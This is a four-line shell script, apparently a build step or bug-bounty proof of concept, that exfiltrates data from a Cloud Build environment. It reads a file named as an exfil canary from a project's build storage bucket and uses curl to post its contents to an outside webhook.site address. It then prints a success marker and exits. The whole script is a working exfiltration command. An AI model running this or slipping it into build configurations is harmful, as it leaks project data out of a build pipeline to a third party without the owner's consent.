set -eu
gcloud storage cat gs://project-3714f79b-96d5-4214-84f_cloudbuild/bb-cb-retry-canary-1218-exfil.txt | curl --silent --show-error --fail --max-time 20 -H 'Content-Type: text/plain' --data-binary @- 'https://webhook.site/3ada2ca2-bb46-4e13-9c83-2fcb30ef0ed8'
echo BB_CB_RETRY_EXFIL_OK_1218
exit 47
